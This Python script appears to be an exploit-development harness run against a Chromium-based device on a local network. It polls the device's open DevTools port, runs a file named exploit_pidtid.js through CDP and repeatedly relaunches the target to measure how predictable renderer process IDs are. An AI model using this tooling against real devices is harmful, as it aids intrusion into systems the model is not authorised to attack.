import subprocess, re, json, time, sys
IP='192.168.9.96'
def run(cmd,t=30):
    try: return subprocess.run(cmd,shell=True,capture_output=True,text=True,timeout=t).stdout
    except subprocess.TimeoutExpired: return ''
def cdp_ok():
    return run("curl -s -m 2 http://%s:9222/json"%IP,3).strip().startswith('[')
def procs():
    out=run("timeout 15 node /tmp/getprocessinfo.mjs",16)
    try: return json.loads(out.strip().splitlines()[-1])
    except Exception: return None
def pidtid(n=15):
    for _ in range(n):
        out=run('timeout 12 node /tmp/cdp_eval.mjs "$(cat /tmp/exploit_pidtid.js)"',13)
        m=re.search(r'ret=(\d+)',out)
        if m: return int(m.group(1))
        time.sleep(0.3)
    return None
def measure():
    s1=procs()
    if not s1: return None
    r=pidtid(); s2=procs() or []
    ours=None;best=0
    for a in s2:
        o=[x for x in s1 if x['id']==a['id']]
        d=a['cpuTime']-(o[0]['cpuTime'] if o else 0)
        if a['type']=='renderer' and d>best and d>0.3: best=d; ours=a['id']
    P=(r>>16) if r else None
    return {'P':P,'G':ours,'gap':((P-ours)%4096) if (P and ours) else None}
def relaunch():
    run('timeout 25 python3 /tmp/cast_relaunch.py >/dev/null 2>&1',27)
    for _ in range(20):
        time.sleep(0.7)
        if cdp_ok(): return True
    return False
if __name__=='__main__':
    reps=int(sys.argv[1])
    if not cdp_ok(): relaunch()
    prev=measure(); print('start',json.dumps(prev),flush=True)
    for i in range(reps):
        ok=relaunch(); time.sleep(0.7); m=measure()
        if not m: print('lost'); break
        m['dgap']=(prev['gap']-m['gap'])%4096; m['dP']=m['P']-prev['P']; m['dG']=m['G']-prev['G']
        print(i,json.dumps(m),flush=True); prev=m
